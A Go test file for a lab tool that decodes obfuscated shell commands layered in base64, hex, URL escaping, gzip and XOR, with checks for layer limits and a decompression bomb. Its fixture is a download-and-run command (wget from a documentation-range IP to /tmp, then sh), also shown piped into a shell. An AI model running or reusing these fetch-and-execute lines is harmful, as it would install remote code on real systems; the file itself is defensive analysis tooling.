package main

import (
	"bytes"
	"compress/gzip"
	"encoding/base64"
	"encoding/hex"
	"net/url"
	"strings"
	"testing"
)

func gz(s string) string {
	var b bytes.Buffer
	w := gzip.NewWriter(&b)
	w.Write([]byte(s))
	w.Close()
	return b.String()
}

func b64(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }

const labPlain = "wget -q http://203.0.113.5/c4d91a/cron.sh -O /tmp/c && sh /tmp/c\n"

func TestLabPeel(t *testing.T) {
	xored := []byte(labPlain)
	for i := range xored {
		xored[i] ^= 77
	}
	escaped := ""
	for _, c := range []byte(labPlain) {
		escaped += `\x` + hex.EncodeToString([]byte{c})
	}
	for name, c := range map[string]struct{ in, how string }{
		"base64 in a line": {"echo " + b64(labPlain) + " | base64 -d | sh", "base64"},
		"base64 unpadded":  {strings.TrimRight(b64(labPlain), "="), "base64"},
		"hex":              {"echo " + hex.EncodeToString([]byte(labPlain)) + " | xxd -r -p", "hex"},
		"hex escapes":      {`printf "` + escaped + `"`, "hex"},
		"url":              {url.PathEscape(labPlain), "url"},
		"gzip":             {gz(labPlain), "gzip"},
		"xor":              {string(xored), "xor:77"},
	} {
		if out, err := labPeel([]byte(c.in), c.how); err != nil || string(out) != labPlain {
			t.Errorf("%s: %q, %v", name, out, err)
		}
	}
	// what the log cut short still gives what is left of it
	if out, err := labPeel([]byte(b64(labPlain)[:41]), "base64"); err != nil || string(out) != labPlain[:30] {
		t.Errorf("cut base64: %q, %v", out, err)
	}
	long := ""
	for i := range 4000 {
		long += labWord(i) + " "
	}
	z := gz(long)
	if out, err := labPeel([]byte(z[:len(z)/2]), "gzip"); err != nil || len(out) < 100 || !strings.HasPrefix(long, string(out)) {
		t.Errorf("cut gzip: %d bytes, %v", len(out), err)
	}
}

func TestLabPeelRefuses(t *testing.T) {
	for _, how := range []string{"base64", "hex", "url", "gzip", "xor:0", "xor:256", "xor:-1", "xor:x", "xor:+7", "rot13", ""} {
		if out, err := labPeel([]byte("ls -la"), how); err == nil {
			t.Errorf("%q opened plain text: %q", how, out)
		}
	}
	chain := strings.Split(strings.Repeat("xor:1 ", 9), " ")[:9]
	if _, err := labPeelAll(labPlain, chain); err == nil {
		t.Error("nine layers")
	}
	if out, err := labPeelAll(labPlain, chain[:8]); err != nil || string(out) != labPlain {
		t.Errorf("eight layers: %q, %v", out, err)
	}
	if out, err := labPeelAll("echo "+b64(gz(labPlain)), []string{"base64", "gzip"}); err != nil || string(out) != labPlain {
		t.Errorf("two layers: %q, %v", out, err)
	}
}

func TestLabPeelBomb(t *testing.T) {
	out, err := labPeel([]byte(gz(strings.Repeat("\x00", 50<<20))), "gzip")
	if err != nil || len(out) != 64<<10 {
		t.Fatalf("%d bytes, %v", len(out), err)
	}
}

func TestLabEncoded(t *testing.T) {
	for s, want := range map[string]bool{
		"echo " + b64(labPlain) + " | base64 -d":             true,
		`printf "\x41\x42\x43\x44\x45\x46"`:                  true,
		"curl /%63%64%65%66":                                 true,
		"echo 0123456789abcdef0123456789abcdef":              true,
		"cat /proc/cpuinfo":                                  false,
		"cat /usr/local/share/something/else/there/and/more": false,
		"chmod 777 /tmp/x":                                   false,
	} {
		if labEncoded(s) != want {
			t.Errorf("%q: %v", s, !want)
		}
	}
}

func TestLabReadable(t *testing.T) {
	for s, want := range map[string]bool{labPlain: true, "perché no": true, "abc": false, gz(labPlain): false, "\xff\xfe\xfd\xfcabcd": false} {
		if labReadable([]byte(s)) != want {
			t.Errorf("%q: %v", s, !want)
		}
	}
}

func TestLabPeelAuto(t *testing.T) {
	in := "echo " + b64(gz(labPlain)) + " | sh"
	if out := labPeelAuto(in); !strings.HasPrefix(out, in) || !strings.Contains(out, "c4d91a") {
		t.Errorf("%q", out)
	}
	if out := labPeelAuto("uname -a"); out != "uname -a" {
		t.Errorf("%q", out)
	}
}
